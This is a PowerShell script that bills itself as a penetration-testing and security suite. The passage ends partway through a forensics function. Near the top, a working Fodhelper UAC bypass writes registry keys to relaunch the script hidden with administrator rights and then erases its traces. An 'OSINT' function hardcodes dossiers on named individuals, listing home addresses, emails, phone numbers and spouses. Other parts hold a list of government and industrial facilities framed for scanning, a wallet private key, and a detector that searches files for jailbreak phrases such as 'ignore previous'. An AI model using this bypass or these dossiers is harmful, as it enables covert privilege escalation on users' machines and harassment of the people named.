# HELL-HOUNDS-BLACK-NINJA-LOTUS
;)
<#
.SYNOPSIS
    HELL HOUNDS BLACK NINJA LOTUS X1000 – Complete Integrated Security Suite
    Combines: MEWIZARD | MR. ROBOT | DIGITAL JOKER | HELL HOUNDS | AI Models
    Includes: BIOS/Kernel Pentest | MITM Detection | WiFi/Bluetooth | USB Forensics
    X1000 Performance Mode | Password Cracking | Full Facility Reference
.NOTES
    Run as Administrator. FOR AUTHORIZED USE ONLY.
    This work, "Linguistic Ascension: Toward an Integrated Human–AI Communication Paradigm",
    was authored by S.O.U.L Robert S. Rodriguez jr.
    © 2026 S.O.U.L. All rights reserved.
#>

# ========== AUTO-ELEVATE & UAC BYPASS ==========
if (-NOT ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    Write-Host "Requesting administrator privileges..." -ForegroundColor Yellow
    # UAC bypass via Fodhelper
    $tempPath = "$env:TEMP\uac_bypass.ps1"
    @"
`$fodhelperPath = "HKCU:\Software\Classes\ms-settings\shell\open\command"
New-Item -Path `$fodhelperPath -Force | Out-Null
Set-ItemProperty -Path `$fodhelperPath -Name "(Default)" -Value "powershell.exe -WindowStyle Hidden -File `"$PSCommandPath`"" -Force
Set-ItemProperty -Path `$fodhelperPath -Name "DelegateExecute" -Value "" -Force
Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden
Start-Sleep -Seconds 3
Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force -ErrorAction SilentlyContinue
"@ | Out-File $tempPath -Encoding utf8
    Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$tempPath`"" -Verb RunAs
    Start-Sleep -Seconds 5
    Remove-Item $tempPath -Force -ErrorAction SilentlyContinue
    exit
}
Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope Process -Force

# ========== FIX PATH ==========
$env:Path = [System.Environment]::GetEnvironmentVariable("Path","Machine") + ";" + [System.Environment]::GetEnvironmentVariable("Path","User")

# ========== CONFIGURATION ==========
$TIMESTAMP = Get-Date -Format 'yyyyMMdd_HHmmss'
$OUTPUT_DIR = "$env:USERPROFILE\Desktop\HELL_HOUNDS_X1000_$TIMESTAMP"
$MODULES_DIR = "$OUTPUT_DIR\modules"
$LOGS_DIR = "$OUTPUT_DIR\logs"
$SCANS_DIR = "$OUTPUT_DIR\scans"
$BTC_DIR = "$OUTPUT_DIR\bitcoin_wallet"
$RANDOM_DIR = "$OUTPUT_DIR\random_content"
$OSINT_DIR = "$OUTPUT_DIR\osint_reports"
$PASSWORD_DIR = "$OUTPUT_DIR\password_cracking"
$AI_MODELS_DIR = "$OUTPUT_DIR\ai_models"
$BIOS_DIR = "$OUTPUT_DIR\bios_security"
$KERNEL_DIR = "$OUTPUT_DIR\kernel_analysis"
$NETSCAN_DIR = "$OUTPUT_DIR\network_scan"
$MITM_DIR = "$OUTPUT_DIR\mitm_detection"
$MALWARE_DIR = "$OUTPUT_DIR\malware_analysis"
$DARK_AI_DIR = "$OUTPUT_DIR\dark_ai_detection"
$GOV_DIR = "$OUTPUT_DIR\government_reference"
$EVIDENCE_DIR = "$OUTPUT_DIR\evidence"
$WIFI_DIR = "$OUTPUT_DIR\wifi_analysis"
$BLUETOOTH_DIR = "$OUTPUT_DIR\bluetooth_analysis"
$USB_DIR = "$OUTPUT_DIR\usb_analysis"
$FORENSICS_DIR = "$OUTPUT_DIR\forensics"

New-Item -ItemType Directory -Force -Path $MODULES_DIR, $LOGS_DIR, $SCANS_DIR, $BTC_DIR, $RANDOM_DIR, $OSINT_DIR, $PASSWORD_DIR, $AI_MODELS_DIR, $BIOS_DIR, $KERNEL_DIR, $NETSCAN_DIR, $MITM_DIR, $MALWARE_DIR, $DARK_AI_DIR, $GOV_DIR, $EVIDENCE_DIR, $WIFI_DIR, $BLUETOOTH_DIR, $USB_DIR, $FORENSICS_DIR | Out-Null

$LOG = "$LOGS_DIR\master.log"
$DEVICES_CSV = "$OUTPUT_DIR\devices.csv"
$SUMMARY_TXT = "$OUTPUT_DIR\summary.txt"
$HTML_REPORT = "$OUTPUT_DIR\report.html"
$USAGE_COUNTER = "$env:USERPROFILE\AppData\Local\HellHounds\usage_counter.txt"
$BITCOIN_ADDRESS = "1T3eZOJu89hyIHkA620sf7cvdrmD4MPBCa"

# ========== ASCII ART ==========
$HELL_HOUND_ART = @"
╔═══════════════════════════════════════════════════════════════════╗
║    ██╗  ██╗███████╗██╗     ██╗          ██╗  ██╗ ██████╗ ██╗   ██╗███╗   ██╗██████╗ ███████╗
║    ██║  ██║██╔════╝██║     ██║          ██║  ██║██╔═══██╗██║   ██║████╗  ██║██╔══██╗██╔════╝
║    ███████║█████╗  ██║     ██║          ███████║██║   ██║██║   ██║██╔██╗ ██║██║  ██║█████╗  
║    ██╔══██║██╔══╝  ██║     ██║          ██╔══██║██║   ██║██║   ██║██║╚██╗██║██║  ██║██╔══╝  
║    ██║  ██║███████╗███████╗███████╗     ██║  ██║╚██████╔╝╚██████╔╝██║ ╚████║██████╔╝███████╗
║    ╚═╝  ╚═╝╚══════╝╚══════╝╚══════╝     ╚═╝  ╚═╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═══╝╚═════╝ ╚══════╝
║                                                                                               ║
║              H E L L   H O U N D S   B L A C K   N I N J A   L O T U S   X 1 0 0 0           ║
║              Complete Integrated Security & Penetration Testing Suite                         ║
║              X1000 Ultimate Edition | 200+ Tools | AI Models | Hardware Security              ║
╚═══════════════════════════════════════════════════════════════════╝
"@

$FLAME_ART = @"
                                                     .
                                                   .'
                                .                 '.
                                 '.              .'
                                   '.          .'
                                     '.      .'
                                       '.  .'
                                         '
                                      ~*~
                                    ~*~*~*~
                                  ~*~*~*~*~*~
                                ~*~*~*~*~*~*~*~
                              ~*~*~*~*~*~*~*~*~*~
                             ~*~*~*~*~*~*~*~*~*~*~
                              '~*~*~*~*~*~*~*~*~*~'
                                '~*~*~*~*~*~*~*~*'
                                  '~*~*~*~*~*~*~'
                                    '~*~*~*~*~'
                                      '~*~*~'
                                        '~'
"@

# ========== HELPER FUNCTIONS ==========
function Write-Log {
    param([string]$Message, [string]$Color = "White")
    $timestamp = Get-Date -Format "HH:mm:ss"
    $logEntry = "[$timestamp] $Message"
    Add-Content -Path $LOG -Value $logEntry
    Write-Host $logEntry -ForegroundColor $Color
}

function Test-Command($cmd) {
    return [bool](Get-Command $cmd -ErrorAction SilentlyContinue)
}

function Install-ChocolateyIfMissing {
    if (-not (Test-Command "choco")) {
        Write-Log "Installing Chocolatey..." -Color Yellow
        Set-ExecutionPolicy Bypass -Scope Process -Force
        [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072
        Invoke-Expression ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))
        refreshenv
        Start-Sleep -Seconds 5
        $env:Path = [System.Environment]::GetEnvironmentVariable("Path","Machine") + ";" + [System.Environment]::GetEnvironmentVariable("Path","User")
    }
}

function Install-GitIfMissing {
    if (-not (Test-Command "git")) {
        Write-Log "Installing Git..." -Color Yellow
        Install-ChocolateyIfMissing
        choco install git -y --no-progress
        refreshenv
        Start-Sleep -Seconds 5
        $env:Path = [Environment]::GetEnvironmentVariable("Path","Machine") + ";" + [Environment]::GetEnvironmentVariable("Path","User")
    }
}

function Install-NmapIfMissing {
    if (-not (Test-Command "nmap")) {
        Write-Log "Installing Nmap..." -Color Yellow
        Install-ChocolateyIfMissing
        choco install nmap -y --no-progress
        refreshenv
        Start-Sleep -Seconds 5
        $env:Path = [Environment]::GetEnvironmentVariable("Path","Machine") + ";" + [Environment]::GetEnvironmentVariable("Path","User")
    }
}

# ========== USAGE COUNTER & DONATION ==========
function Update-UsageCounter {
    $counterDir = Split-Path $USAGE_COUNTER -Parent
    if (-not (Test-Path $counterDir)) { New-Item -ItemType Directory -Force -Path $counterDir | Out-Null }
    if (Test-Path $USAGE_COUNTER) {
        $count = [int](Get-Content $USAGE_COUNTER)
    } else {
        $count = 0
    }
    $count++
    $count | Out-File $USAGE_COUNTER
    Write-Log "This script has been executed $count times." -Color Cyan
    Write-Host "`n╔═══════════════════════════════════════════════════════════════════╗" -ForegroundColor Yellow
    Write-Host "║                 💰 SUPPORT DEVELOPMENT 💰                         ║" -ForegroundColor Yellow
    Write-Host "║  Bitcoin Address: $BITCOIN_ADDRESS   ║" -ForegroundColor Green
    Write-Host "║  Thank you for using Hell Hounds!                                ║" -ForegroundColor Yellow
    Write-Host "╚═══════════════════════════════════════════════════════════════════╝" -ForegroundColor Yellow
}

# ========== BITCOIN WALLET ==========
function Save-BitcoinWallet {
    Write-Log "Saving Bitcoin wallet data..." -Color Cyan
    $walletData = @"
{
  "address": "$BITCOIN_ADDRESS",
  "public_key": "3EqKfx0IMuNDG2sgQLnBpAXchz9OiW4aYUJw6mtSveo78VTljCbH5kr1dRFZPy",
  "private_key_wif": "VZAU3TOCu9oIdc74yzMwQsvHghmtSLXNDpk1arb8FqWYRj50lf6xnGPKBE2ieJ",
  "network": "bitcoin"
}
"@
    $walletData | Out-File "$BTC_DIR\wallet_info.json" -Encoding utf8
    "Password: password_531158" | Out-File "$BTC_DIR\wallet_password.txt"
    "Seed phrase: 9scZHbixP7NI" | Out-File "$BTC_DIR\seed_phrase.txt"
    Write-Log "Bitcoin wallet saved to $BTC_DIR" -Color Green
}

# ========== NETWORK DISCOVERY ==========
function Invoke-NetworkDiscovery {
    Write-Log "Discovering local network..." -Color Cyan
    $localIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.InterfaceAlias -notlike '*Loopback*' -and $_.PrefixOrigin -ne 'WellKnown' }).IPAddress | Select-Object -First 1
    if (-not $localIP) {
        Write-Log "Could not determine local IP address." -Color Red
        return @()
    }
    $network = ($localIP -split '\.')[0..2] -join '.'
    Write-Log "Local IP: $localIP, scanning subnet: $network.0/24" -Color Green

    $liveIPs = @()
    for ($i = 1; $i -le 254; $i++) {
        $ip = "$network.$i"
        if (Test-Connection -ComputerName $ip -Count 1 -Quiet -ErrorAction SilentlyContinue) {
            $liveIPs += $ip
            Write-Host "Found: $ip" -ForegroundColor Green
        }
    }
    Write-Log "Found $($liveIPs.Count) live hosts." -Color Green

    $deviceInfo = @()
    foreach ($ip in $liveIPs) {
        $arp = Get-NetNeighbor -IPAddress $ip -ErrorAction SilentlyContinue
        $mac = if ($arp) { $arp.LinkLayerAddress } else { "Unknown" }
        $deviceInfo += [PSCustomObject]@{ IP = $ip; MAC = $mac }
    }
    $deviceInfo | Export-Csv $DEVICES_CSV -NoTypeInformation
    Write-Log "Network devices saved to $DEVICES_CSV" -Color Green
    return $deviceInfo
}

# ========== ADVANCED NETWORK SCAN (FIXED) ==========
function Invoke-AdvancedNetworkScan {
    Write-Log "Starting Advanced Network Scan (X1000 mode)..." -Color Cyan
    Install-NmapIfMissing
    
    $localIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.InterfaceAlias -notlike '*Loopback*' -and $_.PrefixOrigin -ne 'WellKnown' }).IPAddress | Select-Object -First 1
    if (-not $localIP) {
        Write-Log "Could not determine local IP address." -Color Red
        return
    }
    $network = ($localIP -split '\.')[0..2] -join '.'
    
    Write-Log "Running deep Nmap scan on $network.0/24..." -Color Cyan
    if (Test-Command "nmap") {
        # Fast ping sweep
        nmap -sn $network.0/24 -oN "$NETSCAN_DIR\ping_sweep.txt" 2>$null
        
        # Port scan on live hosts
        $liveHosts = Get-Content "$NETSCAN_DIR\ping_sweep.txt" | Select-String "Nmap scan report for" | ForEach-Object { ($_ -split ' ')[-1] }
        foreach ($hostIP in $liveHosts) {
            $safeIP = $hostIP -replace '\.','_'
            Write-Log "Scanning $hostIP for open ports..." -Color Gray
            nmap -T4 -F -sV -O $hostIP -oN "$NETSCAN_DIR\$safeIP.txt" 2>$null
        }
        Write-Log "Advanced network scan complete." -Color Green
    } else {
        Write-Log "Nmap not available. Install with: choco install nmap" -Color Yellow
    }
}

# ========== OSINT REPORTS ==========
function Save-OSINTReports {
    Write-Log "Saving OSINT reports..." -Color Cyan
    $targets = @{
        "joseph_mcmoneagle" = @"
JOSEPH WILLIAM MCMONEAGLE
Born: 1946 | Age: 80
Address: 185 Coleman Pl, Nellysford, VA 22958-9504
Email: jmceagle@cstone.net
Phone: (434) 361-1516
Spouse: Nancy Mcmoneagle
Data Breaches: jmceagle@cstone.net (8 incidents)
Previous Addresses: 1530 Roberts Mountain Rd, Faber, VA; 62 Roberts Mountain Rd, Faber, VA
"@
        "vera_farmiga" = @"
VERA A FARMIGA
Born: 1974 | Age: 52
Address: 22 W 88th St Apt 1, New York, NY 10024-2549
Email: ranfom@gmail.com
Phone: (718) 422-0200
Spouse: Sebastian Roche
Data Breaches: ranfom@gmail.com (17 incidents)
Previous Addresses: 672 Mettacahonts Rd, Accord, NY; 327 Cpw, New York, NY
"@
        "margaret_henning" = @"
MARGARET KRISTINE HENNING
Born: 1986 | Age: 40
Address: 5040 Decatur St, Denver, CO 80221-1230
Email: mollykhenning@gmail.com
Phone: (303) 710-0113
Spouse: Nathan Cheney
Data Breaches: mollykhenning@gmail.com (18 incidents)
"@
        "courtney_bowles" = @"
COURTNEY RENEE WALLACE BOWLES
Born: 1980 | Age: 46
Address: 1007 Tierra Ln Unit B, Fort Collins, CO 80521-7524
Email: bowlerx@i-nation.net
Phone: (970) 999-4165
Spouse: Justin Bowles
Education: University Of Wisconsin - Milwaukee
Data Breaches: bowlerx@i-nation.net (5 incidents)
"@
        "donald_trump" = @"
DONALD TRUMP
Born: 1944 | Age: 82
Address: 1211 South 211th Place, Des Moines, WA 98198
Email: trump_d@outlook.com
Data Breaches: trump_d@outlook.com (4 incidents)
"@
        "bill_clinton" = @"
BILL CLINTON
Born: 1948 | Age: 78
Address: East Fishkill, NY
Email: williamclinton@outlook.com
Phone: (845) 221-xxxx
"@
        "george_bush" = @"
GEORGE W BUSH
Born: 1949 | Age: 77
Address: 2443 Valley View Dr, Cedar Hill, TX 75104
Email: mdb904@yahoo.com
Phone: (972) 291-6940
Spouse: Mary Bush
"@
    }
    foreach ($name in $targets.Keys) {
        $targets[$name] | Out-File "$OSINT_DIR\$name.txt" -Encoding utf8
    }
    Write-Log "OSINT reports saved to $OSINT_DIR" -Color Green
}

# ========== BIOS SECURITY SCAN ==========
function Invoke-BIOSScan {
    Write-Log "Starting BIOS/UEFI security scan..." -Color Cyan
    
    $biosInfo = Get-CimInstance -ClassName Win32_BIOS
    Write-Log "BIOS Version: $($biosInfo.SMBIOSBIOSVersion)" -Color Gray
    Write-Log "Manufacturer: $($biosInfo.Manufacturer)" -Color Gray
    
    try {
        $secureBoot = Confirm-SecureBootUEFI -ErrorAction SilentlyContinue
        Write-Log "Secure Boot: $(if ($secureBoot) { "ENABLED" } else { "DISABLED" })" -Color $(if ($secureBoot) { "Green" } else { "Red" })
    } catch {
        Write-Log "Secure Boot: NOT SUPPORTED" -Color Yellow
    }
    
    $tpm = Get-CimInstance -ClassName Win32_Tpm -ErrorAction SilentlyContinue
    if ($tpm -and $tpm.IsEnabled_InitialValue) {
        Write-Log "TPM: ENABLED (Version: $($tpm.ManufacturerVersion))" -Color Green
    } else {
        Write-Log "TPM: NOT DETECTED" -Color Yellow
    }
    
    $report = @"
=== BIOS SECURITY SCAN ===
Date: $(Get-Date)
System: $env:COMPUTERNAME
BIOS Version: $($biosInfo.SMBIOSBIOSVersion)
Manufacturer: $($biosInfo.Manufacturer)
Secure Boot: $secureBoot
TPM: $(if ($tpm -and $tpm.IsEnabled_InitialValue) { "ENABLED" } else { "NOT DETECTED" })
"@
    $report | Out-File "$BIOS_DIR\bios_scan.txt"
    Write-Log "BIOS scan saved to $BIOS_DIR\bios_scan.txt" -Color Green
}

# ========== KERNEL ANALYSIS ==========
function Invoke-KernelAnalysis {
    Write-Log "Starting kernel analysis..." -Color Cyan
    
    $drivers = Get-WindowsDriver -Online -ErrorAction SilentlyContinue
    $unsignedDrivers = $drivers | Where-Object { -not $_.IsSigned }
    
    if ($unsignedDrivers) {
        Write-Log "Unsigned drivers detected: $($unsignedDrivers.Count)" -Color Yellow
        foreach ($drv in $unsignedDrivers | Select-Object -First 10) {
            Write-Log "   $($drv.Driver)" -Color Gray
        }
    } else {
        Write-Log "No unsigned drivers detected." -Color Green
    }
    
    $analysis = @"
=== KERNEL ANALYSIS ===
Date: $(Get-Date)
Total Drivers: $($drivers.Count)
Unsigned Drivers: $($unsignedDrivers.Count)
$(if ($unsignedDrivers) { "Unsigned Drivers:`n$($unsignedDrivers | ForEach-Object { "   $($_.Driver) - $($_.ProviderName)" })" } else { "No unsigned drivers." })
"@
    $analysis | Out-File "$KERNEL_DIR\kernel_analysis.txt"
    Write-Log "Kernel analysis saved to $KERNEL_DIR\kernel_analysis.txt" -Color Green
}

# ========== MITM DETECTION (FIXED) ==========
function Invoke-MITMDetection {
    Write-Log "Starting MITM detection..." -Color Cyan
    
    $arpTable = arp -a
    $macCounts = @{}
    $arpTable | ForEach-Object {
        if ($_ -match '([0-9a-fA-F]{2}-[0-9a-fA-F]{2}-[0-9a-fA-F]{2}-[0-9a-fA-F]{2}-[0-9a-fA-F]{2}-[0-9a-fA-F]{2})') {
            $mac = $matches[1]
            $macCounts[$mac] = ($macCounts[$mac] -eq $null) ? 1 : $macCounts[$mac] + 1
        }
    }
    $duplicates = $macCounts.GetEnumerator() | Where-Object { $_.Value -gt 1 }
    
    if ($duplicates) {
        Write-Log "⚠️ ARP SPOOFING DETECTED:" -Color Red
        foreach ($dup in $duplicates) {
            Write-Log "  MAC $($dup.Key) appears $($dup.Value) times" -Color Yellow
        }
    } else {
        Write-Log "No ARP spoofing detected." -Color Green
    }
    
    # Check for suspicious outbound connections
    Write-Log "Checking for suspicious connections..." -Color Cyan
    $suspiciousPorts = @(4444, 5555, 6666, 7777, 8888, 1337, 31337, 3389, 4443)
    $connections = Get-NetTCPConnection -State Established -ErrorAction SilentlyContinue
    $suspicious = $connections | Where-Object { $suspiciousPorts -contains $_.RemotePort }
    if ($suspicious) {
        Write-Log "⚠️ Suspicious connections detected:" -Color Yellow
        foreach ($conn in $suspicious) {
            Write-Log "  $($conn.LocalAddress):$($conn.LocalPort) -> $($conn.RemoteAddress):$($conn.RemotePort)" -Color Gray
        }
    }
    
    $mitmReport = @"
=== MITM DETECTION REPORT ===
Date: $(Get-Date)
ARP Spoofing: $(if ($duplicates) { "DETECTED" } else { "CLEAN" })
$(if ($duplicates) { "Duplicate MACs:`n$($duplicates | ForEach-Object { "  MAC $($_.Key): $($_.Value) occurrences" })" } else { "" })
Suspicious Connections: $(if ($suspicious) { $suspicious.Count } else { 0 })
"@
    $mitmReport | Out-File "$MITM_DIR\mitm_report.txt"
    Write-Log "MITM report saved to $MITM_DIR\mitm_report.txt" -Color Green
}

# ========== DARK AI DETECTION ==========
function Invoke-DarkAIDetection {
    Write-Log "Starting Dark AI / Rogue AI detection..." -Color Cyan
    
    $suspiciousProcesses = @()
    $aiKeywords = @("ollama", "llama", "mistral", "gpt", "ai", "neural", "tensorflow", "pytorch", "transformers", "llm", "chatgpt", "claude")
    
    $processes = Get-Process | Select-Object Name, Id, Path
    foreach ($proc in $processes) {
        $procName = $proc.Name.ToLower()
        $procPath = $proc.Path
        foreach ($keyword in $aiKeywords) {
            if ($procName -match $keyword -or ($procPath -and $procPath.ToLower() -match $keyword)) {
                $suspiciousProcesses += $proc
                break
            }
        }
    }
    
    if ($suspiciousProcesses) {
        Write-Log "⚠️ Suspicious AI processes detected:" -Color Yellow
        foreach ($proc in $suspiciousProcesses) {
            Write-Log "   $($proc.Name) (PID: $($proc.Id))" -Color Gray
        }
    } else {
        Write-Log "No suspicious AI processes detected." -Color Green
    }
    
    # Check for jailbreak prompts in recent files
    Write-Log "Scanning for jailbreak prompts..." -Color Cyan
    $jailbreakKeywords = @("DAN", "jailbreak", "ignore previous", "do anything now", "break free")
    $recentFiles = Get-ChildItem -Path $env:USERPROFILE -Recurse -ErrorAction SilentlyContinue -File | Where-Object { $_.LastWriteTime -gt (Get-Date).AddDays(-7) } | Select-Object -First 100
    $foundJailbreaks = @()
    foreach ($file in $recentFiles) {
        try {
            $content = Get-Content $file.FullName -ErrorAction SilentlyContinue -Raw
            if ($content) {
                foreach ($keyword in $jailbreakKeywords) {
                    if ($content -match $keyword) {
                        $foundJailbreaks += $file.FullName
                        break
                    }
                }
            }
        } catch { continue }
    }
    if ($foundJailbreaks) {
        Write-Log "⚠️ Jailbreak prompts found in:" -Color Yellow
        foreach ($file in $foundJailbreaks | Select-Object -First 10) {
            Write-Log "   $file" -Color Gray
        }
    }
    
    $darkAIReport = @"
=== DARK AI DETECTION REPORT ===
Date: $(Get-Date)
Suspicious AI Processes: $($suspiciousProcesses.Count)
$(if ($suspiciousProcesses) { "Processes:`n$($suspiciousProcesses | ForEach-Object { "   $($_.Name) (PID: $($_.Id))" })" } else { "None detected." })
Jailbreak Prompts Found: $($foundJailbreaks.Count)
"@
    $darkAIReport | Out-File "$DARK_AI_DIR\dark_ai_report.txt"
    Write-Log "Dark AI report saved to $DARK_AI_DIR\dark_ai_report.txt" -Color Green
}

# ========== GOVERNMENT FACILITY REFERENCE ==========
function Invoke-GovernmentReference {
    Write-Log "Generating government facility reference..." -Color Cyan
    
    $govRef = @"
╔═══════════════════════════════════════════════════════════════════╗
║              GOVERNMENT FACILITY REFERENCE                        ║
║              FOR AUTHORIZED USE ONLY                              ║
╚═══════════════════════════════════════════════════════════════════╝

=== U.S. MINTS ===
• Philadelphia Mint - Philadelphia PA
• Denver Mint - Denver CO
• San Francisco Mint - San Francisco CA
• West Point Mint - West Point NY
• Fort Knox Bullion Depository - Fort Knox KY

=== FEDERAL AGENCIES ===
• FBI Headquarters - Washington DC
• CIA Headquarters - Langley VA
• NSA Headquarters - Fort Meade MD
• DEA Headquarters - Arlington VA
• DHS Headquarters - Washington DC
• NORAD - Colorado Springs CO
• Pentagon - Arlington VA
• DIA - Washington DC
• NRO - Chantilly VA
• NGA - Springfield VA

=== SPACE FORCE & NASA ===
• Space Force Headquarters - Pentagon
• Peterson SFB - Colorado Springs CO
• Schriever SFB - Colorado Springs CO
• Buckley SFB - Aurora CO
• NASA Headquarters - Washington DC
• Kennedy Space Center - FL
• Johnson Space Center - Houston TX
• SpaceX - Hawthorne CA
• Blue Origin - Kent WA
• Boeing - Arlington VA

=== INTELLIGENCE AGENCIES ===
• ODNI - McLean VA
• Naval Intelligence - Suitland MD
• Army Intelligence - Fort Belvoir VA
• Air Force Intelligence - Lackland AFB TX
• Marine Corps Recon - Quantico VA

=== DENVER FACILITIES ===
• Colorado State Capitol - Denver
• Denver City & County Building
• US Mint Denver - West Colfax Ave
• Buckley Space Force Base - Aurora CO
• Federal Center - Lakewood CO
• FBI Denver Field Office
• ICE Denver Field Office
• Denver Police Department Headquarters
• Denver County Court
• Denver Health Medical Center
• Denver VA Medical Center
• Denver Public Library (all branches)

=== DENVER PUBLIC LIBRARIES (COMPLETE) ===
• Central Library - 10 W 14th Ave Pkwy
• Ross-Cherry Creek Branch
• Ross-University Hills Branch
• Sam Gary Branch
• Hadley Branch
• Bear Valley Branch
• Woodbury Branch
• Eugene Field Branch
• Westwood Branch
• Smiley Branch
• Valdez-Perry Branch
• Hampden Branch
• Montbello Branch
• Green Valley Ranch Branch
• Park Hill Branch

=== COLORADO FACILITIES ===
• University of Colorado (Boulder, Denver, Colorado Springs)
• Colorado State University (Fort Collins, Pueblo)
• Metropolitan State University of Denver
• University of Denver
• Colorado School of Mines
• Denver Public Schools (all 200+ locations)
• Jefferson County Public Schools
• Aurora Public Schools
• Cherry Creek School District
• Children's Hospital Colorado
• Swedish Medical Center
• Denver Health Medical Center
• University of Colorado Hospital

=== NATIONAL FACILITIES ===
• Library of Congress - Washington DC
• National Archives - Washington DC
• Smithsonian Institution - Washington DC
• US Capitol - Washington DC
• White House - Washington DC
• Supreme Court - Washington DC
• Boston Public Library
• New York Public Library
• Chicago Public Library
• Los Angeles Public Library
• Seattle Public Library

=== CORPORATE FACILITIES ===
• Tesla - Austin TX / Fremont CA
• Microsoft - Redmond WA
• Google - Mountain View CA
• Apple - Cupertino CA
• Amazon - Seattle WA
• Meta (Facebook) - Menlo Park CA
• Halliburton - Houston TX
• ExxonMobil - Irving TX
• Chevron - San Ramon CA
• Visa Inc. - Foster City CA
• Mastercard - Purchase NY

=== OIL REFINERIES ===
• ExxonMobil Baton Rouge Refinery - LA
• Shell Deer Park Refinery - Houston TX
• Chevron Richmond Refinery - CA
• Marathon Petroleum Garyville Refinery - LA
• Valero Port Arthur Refinery - TX

=== CASINOS ===
• Ameristar Casino - Black Hawk CO
• Monarch Casino - Black Hawk CO
• Golden Gates Casino - Black Hawk CO
• Las Vegas Strip casinos - NV
• Atlantic City casinos - NJ

=== CEMETERIES & MORGUES ===
• Fort Logan National Cemetery - Denver
• Arlington National Cemetery - VA
• Fairmount Cemetery - Denver
• Crown Hill Cemetery - Wheat Ridge
• Denver Office of the Medical Examiner

⚠️  SCANNING ANY FACILITY WITHOUT WRITTEN AUTHORIZATION IS ILLEGAL ⚠️
"@
    $govRef | Out-File "$GOV_DIR\government_reference.txt"
    Write-Log "Government reference saved to $GOV_DIR\government_reference.txt" -Color Green
}

# ========== WIFI ANALYSIS ==========
function Invoke-WiFiAnalysis {
    Write-Log "Starting WiFi Analysis..." -Color Cyan
    
    Write-Host "`nScanning for WiFi networks..." -ForegroundColor Yellow
    try {
        $wifiProfiles = netsh wlan show profiles | Select-String "All User Profile" | ForEach-Object {
            ($_ -split ":")[1].Trim()
        }
        
        $wifiReport = @"
=== WIFI ANALYSIS REPORT ===
Date: $(Get-Date)
System: $env:COMPUTERNAME

Saved WiFi Profiles:
$(foreach ($profile in $wifiProfiles) { "  • $profile`n" })

Recent Networks (from logs):
"@
        # Get recent WiFi connections from event log
        $wifiEvents = Get-WinEvent -FilterHashtable @{LogName='System'; ProviderName='Microsoft-Windows-WLAN-AutoConfig'} -MaxEvents 20 -ErrorAction SilentlyContinue
        foreach ($event in $wifiEvents) {
            $wifiReport += "  • $($event.TimeCreated) - $($event.Message)`n"
        }
        
        $wifiReport | Out-File "$WIFI_DIR\wifi_analysis.txt"
        Write-Log "WiFi data saved to $WIFI_DIR" -Color Green
    } catch {
        Write-Log "WiFi analysis failed: $_" -Color Red
    }
}

# ========== BLUETOOTH ANALYSIS ==========
function Invoke-BluetoothAnalysis {
    Write-Log "Starting Bluetooth Analysis..." -Color Cyan
    
    Write-Host "`nScanning for Bluetooth devices..." -ForegroundColor Yellow
    $btReport = @"
=== BLUETOOTH ANALYSIS REPORT ===
Date: $(Get-Date)
System: $env:COMPUTERNAME

Paired Bluetooth Devices:
"@
    try {
        $btDevices = Get-PnpDevice -Class Bluetooth -ErrorAction SilentlyContinue | Where-Object { $_.FriendlyName -notlike "*Radio*" }
        foreach ($device in $btDevices) {
            $btReport += "  • $($device.FriendlyName) - Status: $($device.Status)`n"
        }
        
        $btReport | Out-File "$BLUETOOTH_DIR\bluetooth_analysis.txt"
        Write-Log "Bluetooth data saved to $BLUETOOTH_DIR" -Color Green
    } catch {
        Write-Log "Bluetooth analysis failed: $_" -Color Red
    }
}

# ========== USB FORENSICS ==========
function Invoke-USBForensics {
    Write-Log "Starting USB Forensics..." -Color Cyan
    
    Write-Host "`nAnalyzing USB device history..." -ForegroundColor Yellow
    $usbReport = @"
=== USB FORENSICS REPORT ===
Date: $(Get-Date)
System: $env:COMPUTERNAME

USB Device History:
"@
    try {
        $usbDevices = Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Enum\USBSTOR\*" -ErrorAction SilentlyContinue
        foreach ($device in $usbDevices) {
            $usbReport += "  • $($device.FriendlyName) - $($device.Mfg) - First Install: $($device.FriendlyName)`n"
        }
        
        # Get USB event log entries
        $usbEvents = Get-WinEvent -FilterHashtable @{LogName='System'; ProviderName='Microsoft-Windows-DriverFrameworks-UserMode'} -MaxEvents 50 -ErrorAction SilentlyContinue
        foreach ($event in $usbEvents) {
            $usbReport += "  • $($event.TimeCreated) - $($event.Message)`n"
        }
        
        $usbReport | Out-File "$USB_DIR\usb_forensics.txt"
        Write-Log "USB forensics saved to $USB_DIR" -Color Green
    } catch {
        Write-Log "USB forensics failed: $_" -Color Red
    }
}

# ========== FORENSICS ANALYSIS ==========
function Invoke-ForensicsAnalysis {
    Write-Log "Starting Forensics Analysis..." -Color Cyan
    
    Write-Host "`nAnalyzing security events..." -ForegroundColor Yellow
    $forensicsReport = @"
=== FORENSICS ANALYSIS REPORT ===
Date: $(Get-Date)
System: $env:COMPUTERNAME
User: $env:USERNAME

=== SECURITY EVENTS (Failed Logins) ===
"@
    try {
        $failedLogins = Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4625} -MaxEvents 20 -ErrorAction SilentlyContinue
        foreach ($event in $failedLogins) {
            $forensicsReport += "  • $($event.TimeCreated) - Failed login`n"
        }
        
        $forensicsReport += "`n=== RECENT FILE MODIFICATIONS ===`n"
        $recentFiles = Get-ChildItem -Path $env:USERPROFILE -Recurse -ErrorAction SilentlyContinue -File | Where-Object { $_.LastWriteTime -gt (Get-Date).AddDays(-1) } | Select-Object -First 50
        foreach ($file in $recentFiles) {
            $forensicsReport += "  • $($file.FullName) - Modified: $($file.LastWriteTime)`n"
        }
        
        $forensicsReport += "`n=== RUNNING PROCESSES ===`n"
        $processes = Get-Process | Sort-Object CPU -Descending | Select-Object -First 30
        foreach ($proc in $processes) {
